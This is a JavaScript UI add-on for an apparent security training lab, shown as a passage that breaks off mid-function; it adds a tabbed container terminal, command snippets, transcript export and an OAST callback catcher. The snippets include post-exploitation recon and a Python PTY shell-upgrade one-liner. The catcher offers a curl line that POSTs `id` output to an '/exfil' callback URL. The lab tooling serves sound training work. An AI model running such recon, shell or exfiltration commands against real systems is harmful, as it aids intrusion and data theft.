/**
 * CyberLab Addon: Multi-Tab Web Terminal, Security Snippets, Transcript Export & OAST Catcher
 * Coordinates with window.CyberLabBridge and semantic DESIGN.md tokens.
 */
(() => {
  "use strict";

  const SNIPPETS = [
    {
      label: "id && whoami",
      cmd: "id && whoami",
      title: "Print user identity and groups",
    },
    {
      label: "ss -tulpn",
      cmd: "ss -tulpn",
      title: "List listening TCP/UDP sockets",
    },
    { label: "ps aux", cmd: "ps aux", title: "List running processes" },
    { label: "env", cmd: "env", title: "Dump environment variables" },
    {
      label: "ls -la /app",
      cmd: "ls -la /app",
      title: "Inspect /app directory",
    },
    {
      label: "PTY Upgrade",
      cmd: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
      title: "Spawn interactive PTY bash shell via Python",
    },
  ];

  const OAST_POLL_CLOSED_MS = 8000;
  const OAST_POLL_OPEN_MS = 2000;
  const OAST_BRIDGE_CACHE_KEY = "cyberlab_oast_bridge_ip";

  function initAddon() {
    const bridge = window.CyberLabBridge;
    if (!bridge) return;

    const { state, apiFetch, apiPost, escapeHtml, showToast, refreshIcons } =
      bridge;

    // ========================================================================
    // Shared Utilities
    // ========================================================================
    function getEl(id) {
      return document.getElementById(id);
    }

    function setDisplayValue(el, text) {
      if (!el) return;
      const tag = (el.tagName || "").toUpperCase();
      if (tag === "INPUT" || tag === "TEXTAREA") {
        el.value = text;
      } else {
        el.textContent = text;
      }
    }

    function getDisplayValue(el) {
      if (!el) return "";
      const tag = (el.tagName || "").toUpperCase();
      if (tag === "INPUT" || tag === "TEXTAREA") {
        return el.value || "";
      }
      return el.textContent || "";
    }

    function copyTextWithToast(text, label = "Copied to clipboard!") {
      if (!text) {
        showToast("Nothing to copy.", "warning", 2000);
        return;
      }
      if (
        navigator.clipboard &&
        typeof navigator.clipboard.writeText === "function"
      ) {
        navigator.clipboard
          .writeText(text)
          .then(() => showToast(label, "success", 2000))
          .catch(() => showToast("Copy failed.", "error", 2500));
      } else {
        showToast("Clipboard API not available.", "error", 2500);
      }
    }

    function bindClickToCopy(el, label) {
      if (!el || el.dataset.oastCopyBound === "1") return;
      el.dataset.oastCopyBound = "1";
      el.title = el.title || "Click to copy";
      el.classList.add("cursor-pointer");
      el.addEventListener("click", () => {
        const val = getDisplayValue(el).trim();
        if (val) copyTextWithToast(val, label);
      });
    }

    function getTerminalTheme() {
      const isDark =
        document.documentElement.getAttribute("data-theme") !== "light";
      return isDark
        ? {
            background: "#0b0d11",
            foreground: "#f4f3ef",
            cursor: "#e5852b",
            selectionBackground: "#1c212d",
            black: "#0b0d11",
            red: "#ef4444",
            green: "#10b981",
            yellow: "#f59e0b",
            blue: "#3b82f6",
            magenta: "#d946ef",
            cyan: "#06b6d4",
            white: "#f4f3ef",
            brightBlack: "#2b3140",
            brightRed: "#fca5a5",
            brightGreen: "#4ade80",
            brightYellow: "#fbbf24",
            brightBlue: "#60a5fa",
            brightMagenta: "#e879f9",
            brightCyan: "#22d3ee",
            brightWhite: "#ffffff",
          }
        : {
            background: "#f4f3ee",
            foreground: "#141518",
            cursor: "#c25e00",
            selectionBackground: "#eae8e1",
            black: "#141518",
            red: "#dc2626",
            green: "#059669",
            yellow: "#c25e00",
            blue: "#2563eb",
            magenta: "#7c3aed",
            cyan: "#0891b2",
            white: "#f4f3ee",
            brightBlack: "#6b7280",
            brightRed: "#b91c1c",
            brightGreen: "#047857",
            brightYellow: "#9a4900",
            brightBlue: "#1d4ed8",
            brightMagenta: "#6d28d9",
            brightCyan: "#0e7490",
            brightWhite: "#ffffff",
          };
    }

    // ========================================================================
    // MODULE 1: Multi-Tab Terminal, Snippet Bar & Session Transcript Export
    // ========================================================================
    const termState = {
      labName: null,
      containers: [],
      tabs: [],
      activeTabId: null,
      seq: 1,
      snippetsRendered: false,
    };

    // Preserve original bridge terminal getters/senders so primary tab uses app.js cleanly
    const origGetTerminal = bridge.getTerminal;
    const origGetTerminalWs = bridge.getTerminalWs;
    const origSendTerminalInput = bridge.sendTerminalInput;

    function getActiveSecondaryTab() {
      if (!termState.activeTabId || termState.activeTabId === "primary") {
        return null;
      }
      return (
        termState.tabs.find(
          (t) => t.id === termState.activeTabId && !t.isPrimary,
        ) || null
      );
    }

    bridge.getTerminal = () => {
      const sec = getActiveSecondaryTab();
      if (sec) return sec.term || null;
      return origGetTerminal ? origGetTerminal() : state.termInstance;
    };

    bridge.getTerminalWs = () => {
      const sec = getActiveSecondaryTab();
      if (sec) return sec.ws || null;
      return origGetTerminalWs ? origGetTerminalWs() : state.termWs;
    };

    bridge.sendTerminalInput = (text) => {
      const sec = getActiveSecondaryTab();
      if (sec) {
        if (sec.ws && sec.ws.readyState === WebSocket.OPEN) {
          sec.ws.send(text);
          return true;
        }
        return false;
      }
      return origSendTerminalInput ? origSendTerminalInput(text) : false;
    };

    function getContainerDisplayName(containerItem, index = 0) {
      if (!containerItem) return `shell-${index + 1}`;
      if (typeof containerItem === "object") {
        return (
          containerItem.name || containerItem.id || `container-${index + 1}`
        );
      }
      return String(containerItem);
    }

    function shortTabLabel(name, fallback) {
      const raw = (name || fallback || "shell").trim();
      if (raw.length <= 22) return raw;
      return `...${raw.slice(-19)}`;
    }

    function updateBadgeForStatus(status) {
      const badge = getEl("termContainerBadge");
      if (!badge) return;
      const s = String(status || "DISCONNECTED").toUpperCase();
      badge.textContent = s;
      if (s === "CONNECTED" || s === "CONNECTING...") {
        badge.className =
          "text-[11px] font-mono px-2 py-0.5 rounded running-badge shrink-0";
      } else if (s === "ERROR") {
        badge.className =
          "text-[11px] font-mono px-2 py-0.5 rounded danger-badge shrink-0";
      } else {
        badge.className =
          "text-[11px] font-mono px-2 py-0.5 rounded surface-elevated border border-theme text-theme-muted shrink-0";
      }
    }

    function getPrimaryWsStatus() {
      const ws = state.termWs;
      if (!ws) return "DISCONNECTED";
      if (ws.readyState === WebSocket.OPEN) return "CONNECTED";
      if (ws.readyState === WebSocket.CONNECTING) return "CONNECTING...";
      return "DISCONNECTED";
    }

    function getPrimaryPaneElements() {
      const container = getEl("terminalContainer");
      if (!container) return [];
      return Array.from(container.children).filter(
        (el) => !el.hasAttribute("data-tab-pane"),
      );
    }

    function setPaneVisible(el, visible) {
      if (!el) return;
      if (visible) {
        el.style.position = "";
        el.style.inset = "";
        el.style.visibility = "";
        el.style.pointerEvents = "";
        el.style.zIndex = "2";
      } else {
        el.style.position = "absolute";
        el.style.inset = "8px";
        el.style.visibility = "hidden";
        el.style.pointerEvents = "none";
        el.style.zIndex = "0";
      }
    }

    function safeFitSecondaryTab(tab) {
      const modal = getEl("terminalModal");
      if (
        !tab ||
        !tab.fitAddon ||
        !tab.term ||
        !tab.term.element ||
        !tab.paneEl ||
        !modal ||
        modal.classList.contains("hidden") ||
        tab.paneEl.style.visibility === "hidden" ||
        tab.paneEl.offsetWidth <= 0 ||
        tab.paneEl.offsetHeight <= 0
      ) {
        return false;
      }
      try {
        tab.fitAddon.fit();
        return true;
      } catch (_) {
        return false;
      }
    }

    function safeFitPrimaryTab() {
      const modal = getEl("terminalModal");
      const container = getEl("terminalContainer");
      if (
        !state.fitAddonInstance ||
        !state.termInstance ||
        !state.termInstance.element ||
        !modal ||
        modal.classList.contains("hidden") ||
        !container ||
        container.offsetWidth <= 0 ||
        container.offsetHeight <= 0
      ) {
        return false;
      }
      try {
        state.fitAddonInstance.fit();
        return true;
      } catch (_) {
        return false;
      }
    }

    function ensureTabsListElement() {
      const bar = getEl("termTabsBar");
      if (!bar) return null;
      let list = getEl("termTabsList");
      if (!list) {
        list = document.createElement("div");
        list.id = "termTabsList";
        list.className =
          "flex items-center gap-1.5 overflow-x-auto min-w-0 flex-1 scrollbar-thin";
        const newTabBtn = getEl("btnTermNewTab");
        if (newTabBtn && newTabBtn.parentElement === bar) {
          bar.insertBefore(list, newTabBtn);
        } else {
          bar.prepend(list);
        }
      }
      return list;
    }

    function renderTermTabsBar() {
      const list = ensureTabsListElement();
      if (!list) return;

      if (!termState.tabs.length) {
        list.innerHTML = "";
        return;
      }

      list.innerHTML = termState.tabs
        .map((tab, idx) => {
          const isActive = tab.id === termState.activeTabId;
          const status = tab.isPrimary ? getPrimaryWsStatus() : tab.status;
          let dotClass = "bg-current text-theme-muted";
          if (status === "CONNECTED") dotClass = "bg-[var(--running)]";
          else if (status === "CONNECTING...") dotClass = "bg-[var(--warning)]";
          else if (status === "ERROR") dotClass = "bg-[var(--danger)]";

          const titleText =
            tab.containerName || tab.label || `Shell ${idx + 1}`;
          const closeBtn = tab.isPrimary
            ? ""
            : `<button type="button" data-close-tab="${escapeHtml(tab.id)}" aria-label="Close Tab" class="ml-1 p-0.5 rounded text-theme-muted hover:text-theme-danger transition-colors">&times;</button>`;

          return `
            <div
              data-switch-tab="${escapeHtml(tab.id)}"
              role="tab"
              aria-selected="${isActive ? "true" : "false"}"
              tabindex="0"
              title="${escapeHtml(titleText)}"
              class="term-tab ${isActive ? "active" : ""}"
            >
              <span class="w-1.5 h-1.5 rounded-full ${dotClass} shrink-0"></span>
              <span class="truncate max-w-[140px]">${idx + 1}: ${escapeHtml(shortTabLabel(tab.label, "shell"))}</span>
              ${closeBtn}
            </div>
          `;
        })
        .join("");
    }

    function switchToTab(tabId) {
      const target = termState.tabs.find((t) => t.id === tabId);
      if (!target) return;

      termState.activeTabId = tabId;

      const containerEl = getEl("terminalContainer");
      if (containerEl) containerEl.style.position = "relative";

      // Show/hide primary xterm DOM elements via visibility so xterm keeps valid dimensions
      for (const el of getPrimaryPaneElements()) {
        setPaneVisible(el, target.isPrimary);
      }

      // Show/hide secondary tab panes
      for (const t of termState.tabs) {
        if (!t.isPrimary && t.paneEl) {
          t.paneEl.classList.remove("hidden");
          setPaneVisible(t.paneEl, t.id === tabId);
        }
      }

      if (target.isPrimary) {
        updateBadgeForStatus(getPrimaryWsStatus());
      } else {
        updateBadgeForStatus(target.status);
      }

      renderTermTabsBar();

      requestAnimationFrame(() => {
        setTimeout(() => {
          if (target.isPrimary) {
            if (
              safeFitPrimaryTab() &&
              state.termWs &&
              state.termWs.readyState === WebSocket.OPEN
            ) {
              try {
                state.termWs.send(
                  JSON.stringify({
                    type: "resize",
                    cols: state.termInstance.cols,
                    rows: state.termInstance.rows,
                  }),
                );
              } catch (_) {}
            }
            if (state.termInstance) state.termInstance.focus();
          } else {
            if (
              safeFitSecondaryTab(target) &&
              target.ws &&
              target.ws.readyState === WebSocket.OPEN
            ) {
              try {
                target.ws.send(
                  JSON.stringify({
                    type: "resize",
                    cols: target.term.cols,
                    rows: target.term.rows,
                  }),
                );
              } catch (_) {}
            }
            if (target.term) target.term.focus();
          }
        }, 35);
      });
    }

    function disposeSecondaryTab(tab) {
      if (!tab || tab.isPrimary) return;
      if (tab.ws) {
        try {
          tab.ws.onclose = null;
          tab.ws.close();
        } catch (_) {}
        tab.ws = null;
      }
      if (tab.resizeObserver) {
        try {
          tab.resizeObserver.disconnect();
        } catch (_) {}
        tab.resizeObserver = null;
      }
      const oldTerm = tab.term;
      const oldPane = tab.paneEl;
      tab.term = null;
      tab.fitAddon = null;
      tab.paneEl = null;
      if (oldPane) {
        setPaneVisible(oldPane, false);
      }
      if (oldTerm || oldPane) {
        setTimeout(() => {
          if (oldTerm) {
            try {
              oldTerm.dispose();
            } catch (_) {}
          }
          if (oldPane && oldPane.parentElement) {
            oldPane.parentElement.removeChild(oldPane);
          }
        }, 180);
      }
    }

    function closeTabById(tabId) {
      const idx = termState.tabs.findIndex((t) => t.id === tabId);
      if (idx === -1) return;
      const tab = termState.tabs[idx];
      if (tab.isPrimary) return;

      const wasActive = termState.activeTabId === tabId;
      disposeSecondaryTab(tab);
      termState.tabs.splice(idx, 1);

      if (wasActive) {
        const fallback =
          termState.tabs[Math.max(0, idx - 1)] || termState.tabs[0];
        if (fallback) {
          switchToTab(fallback.id);
          return;
        }
      }
      renderTermTabsBar();
    }

    function cleanupAllSecondaryTabs() {
      for (const tab of termState.tabs) {
        if (!tab.isPrimary) {
          disposeSecondaryTab(tab);
        }
      }
      for (const el of getPrimaryPaneElements()) {
        setPaneVisible(el, true);
      }
      termState.tabs = [];
      termState.activeTabId = null;
      termState.labName = null;
      termState.containers = [];
      termState.seq = 1;
      const list = getEl("termTabsList");
      if (list) list.innerHTML = "";
    }

    function pickContainerForNewTab() {
      const selectEl = getEl("termContainerSelect");
      const containers = (termState.containers || []).map((c, i) =>
        getContainerDisplayName(c, i),
      );
      if (containers.length > 1) {
        const used = new Set(
          termState.tabs.map((t) => t.containerName).filter(Boolean),
        );
        const unused = containers.find((c) => !used.has(c));
        if (unused) return unused;
      }
      if (selectEl && selectEl.value) return selectEl.value;
      return containers[0] || null;
    }

    function openSecondaryTab(containerNameOverride = null) {
      const containerEl = getEl("terminalContainer");
      const modal = getEl("terminalModal");
      if (
        !termState.labName ||
        !containerEl ||
        !modal ||
        modal.classList.contains("hidden")
      ) {
        return;
      }
      if (typeof window.Terminal === "undefined") {
        showToast("xterm.js library is not available.", "error");
        return;
      }

      const containerName = containerNameOverride || pickContainerForNewTab();
      termState.seq += 1;
      const tabId = `tab-${termState.seq}`;
      const label = containerName || `${termState.labName} #${termState.seq}`;

      const paneEl = document.createElement("div");
      paneEl.setAttribute("data-tab-pane", tabId);
      paneEl.className = "w-full h-full";
      containerEl.style.position = "relative";
      containerEl.appendChild(paneEl);

      const term = new window.Terminal({
        cursorBlink: true,
        cursorStyle: "block",
        fontFamily: '"JetBrains Mono", "Fira Code", monospace',
        fontSize: 13,
        lineHeight: 1.25,
        theme: getTerminalTheme(),
      });

      const FitClass =
        (window.FitAddon && window.FitAddon.FitAddon) || window.FitAddon;
      const fitAddon = FitClass ? new FitClass() : null;
      if (fitAddon) {
        term.loadAddon(fitAddon);
      }

      const tab = {
        id: tabId,
        isPrimary: false,
        label,
        containerName,
        term,
        fitAddon,
        ws: null,
        resizeObserver: null,
        paneEl,
        status: "CONNECTING...",
      };

      termState.tabs.push(tab);
      term.open(paneEl);
      switchToTab(tabId);
      setTimeout(() => safeFitSecondaryTab(tab), 50);

      const protocol = window.location.protocol === "https:" ? "wss:" : "ws:";
      const containerParam = containerName
        ? `?container=${encodeURIComponent(containerName)}`
        : "";
      const wsUrl = `${protocol}//${window.location.host}/ws/terminal/${encodeURIComponent(termState.labName)}${containerParam}`;
      const ws = new WebSocket(wsUrl);
      ws.binaryType = "arraybuffer";
      tab.ws = ws;

      ws.onopen = () => {
        tab.status = "CONNECTED";
        if (termState.activeTabId === tab.id) {
          updateBadgeForStatus("CONNECTED");
          if (safeFitSecondaryTab(tab)) {
            ws.send(
              JSON.stringify({
                type: "resize",
                cols: term.cols,
                rows: term.rows,
              }),
            );
          }
          term.focus();
        }
        renderTermTabsBar();
      };

      ws.onmessage = (event) => {
        if (typeof event.data === "string") {
          term.write(event.data);
        } else {
          term.write(new Uint8Array(event.data));
        }
      };

      ws.onerror = () => {
        tab.status = "ERROR";
        if (termState.activeTabId === tab.id) {
          updateBadgeForStatus("ERROR");
        }
        renderTermTabsBar();
      };

      ws.onclose = () => {
        tab.status = "DISCONNECTED";
        if (termState.activeTabId === tab.id) {
          updateBadgeForStatus("DISCONNECTED");
        }
        term.write("\r\n\x1b[33m[Shell session disconnected]\x1b[0m\r\n");
        renderTermTabsBar();
      };

      term.onData((data) => {
        if (ws.readyState === WebSocket.OPEN) {
          ws.send(data);
        }
      });

      if (window.ResizeObserver) {
        const ro = new ResizeObserver(() => {
          if (
            termState.activeTabId === tab.id &&
            safeFitSecondaryTab(tab) &&
            ws.readyState === WebSocket.OPEN
          ) {
            ws.send(
              JSON.stringify({
                type: "resize",
                cols: term.cols,
                rows: term.rows,
              }),
            );
          }
        });
        ro.observe(paneEl);
        tab.resizeObserver = ro;
      }
    }

    function renderSnippetBar() {
      const bar = getEl("termSnippetBar");
      if (!bar || termState.snippetsRendered) return;

      bar.innerHTML = `
        <span class="text-[10px] font-semibold uppercase tracking-wider text-theme-muted mr-1 shrink-0">Snippets:</span>
        ${SNIPPETS.map(
          (s, i) => `
          <button
            type="button"
            data-snippet-idx="${i}"
            title="${escapeHtml(`${s.title} — ${s.cmd}`)}"
            class="snippet-chip"
          >
            ${escapeHtml(s.label)}
          </button>
        `,
        ).join("")}
      `;

      bar.addEventListener("click", (e) => {
        const btn = e.target.closest("[data-snippet-idx]");
        if (!btn) return;
        const idx = Number(btn.getAttribute("data-snippet-idx"));
        const snippet = SNIPPETS[idx];
        if (!snippet) return;

        const sent = window.CyberLabBridge.sendTerminalInput(
          snippet.cmd + "\n",
        );
        if (!sent) {
          showToast("Active shell session is not connected.", "warning", 2200);
        }
        const activeTerm = window.CyberLabBridge.getTerminal();
        if (activeTerm && typeof activeTerm.focus === "function") {
          activeTerm.focus();
        }
      });

      termState.snippetsRendered = true;
    }

    function exportActiveTerminalTranscript() {
      const term = window.CyberLabBridge.getTerminal();
      if (!term || !term.buffer || !term.buffer.active) {
        showToast("No active terminal buffer to export.", "warning", 2200);
        return;
      }

      const buf = term.buffer.active;
      const lines = [];
      for (let i = 0; i < buf.length; i++) {
        const line = buf.getLine(i);
        if (!line) continue;
        const text = line.translateToString(true);
        if (line.isWrapped && lines.length > 0) {
          lines[lines.length - 1] += text;
        } else {
          lines.push(text);
        }
      }

      // Trim trailing blank viewport rows
      while (lines.length > 0 && lines[lines.length - 1] === "") {
        lines.pop();
      }

      if (lines.length === 0) {
        showToast("Terminal buffer is empty.", "warning", 2200);
        return;
      }

      const rawLab = termState.labName || state.termActiveLab || "cyberlab";
      const safeLab = String(rawLab).replace(/[^a-zA-Z0-9._-]/g, "_");
      const filename = `${safeLab}-shell.log`;
      const blob = new Blob([lines.join("\n") + "\n"], {
        type: "text/plain;charset=utf-8",
      });
      const url = URL.createObjectURL(blob);
      const a = document.createElement("a");
      a.href = url;
      a.download = filename;
      document.body.appendChild(a);
      a.click();
      a.remove();
      URL.revokeObjectURL(url);
      showToast(
        `Exported ${lines.length} line(s) to ${filename}.`,
        "success",
        2400,
      );
    }

    // Wire #termTabsBar clicks (switch or close tab)
    const tabsBar = getEl("termTabsBar");
    if (tabsBar) {
      tabsBar.addEventListener("click", (e) => {
        const closeBtn = e.target.closest("[data-close-tab]");
        if (closeBtn) {
          e.stopPropagation();
          closeTabById(closeBtn.getAttribute("data-close-tab"));
          return;
        }
        const tabEl = e.target.closest("[data-switch-tab]");
        if (tabEl) {
          switchToTab(tabEl.getAttribute("data-switch-tab"));
        }
      });

      tabsBar.addEventListener("keydown", (e) => {
        if (e.key === "Enter" || e.key === " ") {
          const tabEl = e.target.closest("[data-switch-tab]");
          if (tabEl) {
            e.preventDefault();
            switchToTab(tabEl.getAttribute("data-switch-tab"));
          }
        }
      });
    }

    const btnTermNewTab = getEl("btnTermNewTab");
    if (btnTermNewTab) {
      btnTermNewTab.addEventListener("click", () => {
        openSecondaryTab();
      });
    }

    const btnTermExport = getEl("btnTermExport");
    if (btnTermExport) {
      btnTermExport.addEventListener("click", exportActiveTerminalTranscript);
    }

    // Support Clear button on secondary tabs too (app.js clears primary termInstance)
    const btnTermClear = getEl("btnTermClear");
    if (btnTermClear) {
      btnTermClear.addEventListener("click", () => {
        const sec = getActiveSecondaryTab();
        if (sec && sec.term) {
          sec.term.clear();
          sec.term.focus();
        }
      });
    }

    // Preserve secondary tab panes if app.js's #termContainerSelect.onchange resets #terminalContainer.innerHTML
    const termContainerSelect = getEl("termContainerSelect");
    if (termContainerSelect) {
      termContainerSelect.addEventListener(
        "change",
        () => {
          const containerEl = getEl("terminalContainer");
          const secondaryPanes = termState.tabs
            .filter((t) => !t.isPrimary && t.paneEl)
            .map((t) => t.paneEl);

          for (const p of secondaryPanes) {
            if (p.parentElement === containerEl) {
              containerEl.removeChild(p);
            }
          }

          const primary = termState.tabs.find((t) => t.isPrimary);
          if (primary) {
            primary.containerName = termContainerSelect.value;
            primary.label =
              termContainerSelect.value || termState.labName || "Shell 1";
            termState.activeTabId = primary.id;
          }

          queueMicrotask(() => {
            const c = getEl("terminalContainer");
            if (c) {
              for (const p of secondaryPanes) {
                p.classList.add("hidden");
                c.appendChild(p);
              }
            }
            renderTermTabsBar();
            setTimeout(renderTermTabsBar, 300);
            setTimeout(renderTermTabsBar, 1200);
          });
        },
        true,
      );
    }

    window.addEventListener("cyberlab:terminal-open", (e) => {
      cleanupAllSecondaryTabs();
      const detail = (e && e.detail) || {};
      termState.labName = detail.labName || state.termActiveLab || null;
      termState.containers = Array.isArray(detail.containers)
        ? detail.containers
        : [];
      const primaryContainer =
        detail.containerName ||
        (termState.containers.length
          ? getContainerDisplayName(termState.containers[0], 0)
          : null);

      termState.tabs = [
        {
          id: "primary",
          isPrimary: true,
          label: primaryContainer || termState.labName || "Shell 1",
          containerName: primaryContainer,
          status: getPrimaryWsStatus(),
        },
      ];
      termState.activeTabId = "primary";

      renderSnippetBar();
      renderTermTabsBar();

      // Update primary tab dot once primary WS settles
      setTimeout(renderTermTabsBar, 300);
      setTimeout(renderTermTabsBar, 1200);
    });

    window.addEventListener("cyberlab:terminal-close", () => {
      cleanupAllSecondaryTabs();
    });

    // ========================================================================
    // MODULE 2: Built-In OAST / Callback Catcher (#oastModal)
    // ========================================================================
    let cachedBridgeIp = null;
    try {
      cachedBridgeIp = window.sessionStorage.getItem(OAST_BRIDGE_CACHE_KEY);
    } catch (_) {}

    const oastState = {
      tokens: {},
      events: [],
      activeToken: null,
      bridgeIp: cachedBridgeIp || null,
      expandedIds: new Set(),
      pollTimer: null,
      inFlight: false,
      creatingToken: false,
    };

    function isOastModalOpen() {
      const modal = getEl("oastModal");
      return Boolean(modal && !modal.classList.contains("hidden"));
    }

    function getHostBaseUrl() {
      const port =
        window.location.port ||
        (window.location.protocol === "https:" ? "443" : "8800");
      return `${window.location.protocol}//${window.location.hostname}:${port}`;
    }

    function getBridgeBaseUrl() {
      if (!oastState.bridgeIp) return "";
      const port = window.location.port || "8800";
      return `http://${oastState.bridgeIp}:${port}`;
    }

    function updateOastBadge() {
      const badge = getEl("oastCountBadge");
      if (!badge) return;
      const count = oastState.events.length;
      badge.textContent = String(count);
      badge.classList.toggle("running-badge", count > 0);
      badge.classList.toggle("surface-elevated", count === 0);
      badge.classList.toggle("text-theme-muted", count === 0);
    }

    function renderOastTokenInfo() {
      const tokenDisplay = getEl("oastTokenDisplay");
      const bridgeDisplay = getEl("oastBridgeUrl");
      const curlHint = getEl("oastCurlHint");

      const token = oastState.activeToken;
      if (!token) {
        setDisplayValue(tokenDisplay, "Generating callback token...");
        setDisplayValue(bridgeDisplay, "--");
        setDisplayValue(curlHint, "--");
        return;
      }

      const hostUrl = `${getHostBaseUrl()}/oast/${token}`;
      const bridgeBase = getBridgeBaseUrl();
      const bridgeUrl = bridgeBase ? `${bridgeBase}/oast/${token}` : "";

      setDisplayValue(tokenDisplay, hostUrl);
      setDisplayValue(
        bridgeDisplay,
        bridgeUrl || "Bridge IP unavailable (create token or use host URL)",
      );

      const targetForCurl = bridgeUrl || hostUrl;
      setDisplayValue(
        curlHint,
        `curl -s -X POST "${targetForCurl}/exfil?probe=1" -d "data=$(id)"`,
      );

      bindClickToCopy(tokenDisplay, "Copied callback URL!");
      if (bridgeUrl)
        bindClickToCopy(bridgeDisplay, "Copied Docker bridge URL!");
      bindClickToCopy(curlHint, "Copied curl command!");
    }

    function methodBadgeClass(method) {
      const m = String(method || "GET").toUpperCase();
      if (m === "GET" || m === "HEAD" || m === "OPTIONS") return "accent-badge";
      if (m === "POST" || m === "PUT" || m === "PATCH") return "warning-badge";
      if (m === "DELETE") return "danger-badge";
      return "running-badge";
    }

    function formatEventTime(iso) {
      if (!iso) return "--";
      try {
        const d = new Date(iso);
        if (Number.isNaN(d.getTime())) return String(iso);
        return d.toLocaleTimeString([], {
          hour12: false,
          hour: "2-digit",
          minute: "2-digit",
          second: "2-digit",
        });
      } catch (_) {
        return String(iso);
      }
    }

    function summarizeHeaders(headers) {
      if (!headers || typeof headers !== "object") return "0 headers";
      const keys = Object.keys(headers);
      if (!keys.length) return "0 headers";
      const ua = headers["user-agent"] || headers["User-Agent"];
      const ct = headers["content-type"] || headers["Content-Type"];
      const parts = [];
      if (ua) parts.push(`UA: ${String(ua).slice(0, 28)}`);
      if (ct) parts.push(`CT: ${String(ct).slice(0, 24)}`);
      if (!parts.length) {
        parts.push(`${keys[0]}: ${String(headers[keys[0]]).slice(0, 26)}`);
      }
      return `${parts.join(" | ")} (${keys.length})`;
    }

    function renderOastEventsTable() {
      const target = getEl("oastEventsTable");
      if (!target) return;

      const tag = (target.tagName || "").toUpperCase();
      const events = oastState.events;

      if (!events.length) {
        const emptyHtml = `
          <div class="p-6 text-center text-xs text-theme-muted font-mono">
            No OAST callbacks captured yet. Send HTTP requests to your token URL from any lab container.
          </div>
        `;
        if (tag === "TBODY") {
          target.innerHTML = `<tr><td colspan="7" class="p-6 text-center text-xs text-theme-muted font-mono">No OAST callbacks captured yet. Send HTTP requests to your token URL from any lab container.</td></tr>`;
        } else {
          target.innerHTML = emptyHtml;
        }
        return;
      }

      const rowsHtml = events
        .map((ev) => {
          const evId = String(ev.id || "");
          const isExpanded = oastState.expandedIds.has(evId);
          const fullPath = ev.query
            ? `${ev.path || "/"}?${ev.query}`
            : ev.path || "/";
          const bodyPreview = ev.body
            ? `${String(ev.body).slice(0, 40)}${String(ev.body).length > 40 ? "..." : ""}`
            : "(empty)";
          const headersSummary = summarizeHeaders(ev.headers);
          const prettyHeaders = JSON.stringify(ev.headers || {}, null, 2);

          const mainRow = `
            <tr data-oast-row="${escapeHtml(evId)}" class="border-b border-theme surface-hover cursor-pointer transition-colors">
              <td class="px-3 py-2 font-mono text-[11px] text-theme-muted whitespace-nowrap" title="${escapeHtml(ev.timestamp || "")}">${escapeHtml(formatEventTime(ev.timestamp))}</td>
              <td class="px-3 py-2 font-mono text-[11px] text-theme-accent whitespace-nowrap">${escapeHtml(ev.token || "")}</td>
              <td class="px-3 py-2 whitespace-nowrap">
                <span class="px-1.5 py-0.5 rounded text-[10px] font-mono font-semibold ${methodBadgeClass(ev.method)}">${escapeHtml(ev.method || "GET")}</span>
              </td>
              <td class="px-3 py-2 font-mono text-[11px] text-theme-primary max-w-[220px] truncate" title="${escapeHtml(fullPath)}">${escapeHtml(fullPath)}</td>
              <td class="px-3 py-2 font-mono text-[11px] text-theme-secondary whitespace-nowrap">${escapeHtml(ev.client_ip || "--")}</td>
              <td class="px-3 py-2 font-mono text-[11px] text-theme-muted max-w-[220px] truncate" title="${escapeHtml(headersSummary)}">${escapeHtml(headersSummary)}</td>
              <td class="px-3 py-2 text-right whitespace-nowrap">
                <button
                  type="button"
                  data-oast-toggle="${escapeHtml(evId)}"
                  class="btn-ghost px-2 py-0.5 rounded text-[11px] font-mono"
                >
                  ${isExpanded ? "Hide" : escapeHtml(bodyPreview)}
                </button>
              </td>
            </tr>
          `;

          const detailRow = isExpanded
            ? `
            <tr class="border-b border-theme surface-canvas">
              <td colspan="7" class="p-3 space-y-2.5">
                <div class="grid grid-cols-1 lg:grid-cols-2 gap-3">
                  <div class="space-y-1">
                    <div class="text-[10px] font-semibold uppercase tracking-wider text-theme-muted">Request Headers</div>
                    <pre class="surface-rail border border-theme rounded-lg p-2.5 font-mono text-[11px] text-theme-secondary max-h-44 overflow-auto whitespace-pre-wrap break-all">${escapeHtml(prettyHeaders)}</pre>
                  </div>
                  <div class="space-y-1">
                    <div class="flex items-center justify-between">
                      <span class="text-[10px] font-semibold uppercase tracking-wider text-theme-muted">
                        Raw Request Body ${ev.body_truncated ? "(truncated at 8KB)" : ""}
                      </span>
                      <button
                        type="button"
                        data-oast-copy-body="${escapeHtml(evId)}"
                        class="btn-ghost px-2 py-0.5 rounded text-[10px] font-medium"
                      >
                        Copy Body
                      </button>
                    </div>
                    <pre class="surface-rail border border-theme rounded-lg p-2.5 font-mono text-[11px] text-theme-primary max-h-44 overflow-auto whitespace-pre-wrap break-all">${escapeHtml(ev.body || "(empty body)")}</pre>
                  </div>
                </div>
              </td>
            </tr>
          `
            : "";

          return mainRow + detailRow;
        })
        .join("");

      if (tag === "TBODY") {
        target.innerHTML = rowsHtml;
      } else if (tag === "TABLE") {
        target.innerHTML = `
          <thead class="surface-rail border-b border-theme text-[11px] uppercase tracking-wider text-theme-muted">
            <tr>
              <th class="px-3 py-2 font-semibold">Time</th>
              <th class="px-3 py-2 font-semibold">Token</th>
              <th class="px-3 py-2 font-semibold">Method</th>
              <th class="px-3 py-2 font-semibold">Path &amp; Query</th>
              <th class="px-3 py-2 font-semibold">Client IP</th>
              <th class="px-3 py-2 font-semibold">Headers</th>
              <th class="px-3 py-2 font-semibold text-right">Body</th>
            </tr>
          </thead>
          <tbody>${rowsHtml}</tbody>
        `;
      } else {
        target.innerHTML = `
          <table class="w-full text-left border-collapse text-xs">
            <thead class="surface-rail border-b border-theme text-[11px] uppercase tracking-wider text-theme-muted">
              <tr>
                <th class="px-3 py-2 font-semibold">Time</th>
                <th class="px-3 py-2 font-semibold">Token</th>
                <th class="px-3 py-2 font-semibold">Method</th>
                <th class="px-3 py-2 font-semibold">Path &amp; Query</th>
                <th class="px-3 py-2 font-semibold">Client IP</th>
                <th class="px-3 py-2 font-semibold">Headers</th>
                <th class="px-3 py-2 font-semibold text-right">Body</th>
              </tr>
            </thead>
            <tbody>${rowsHtml}</tbody>
          </table>
        `;
      }
    }

    async function fetchOastEvents(silent = true) {
      if (oastState.inFlight) return;
      oastState.inFlight = true;
      try {
        const res = await apiFetch("/api/oast/events");
        if (res && res.success !== false) {
          oastState.events = Array.isArray(res.events) ? res.events : [];
          oastState.tokens =
            res.tokens && typeof res.tokens === "object" ? res.tokens : {};
          if (!oastState.activeToken) {
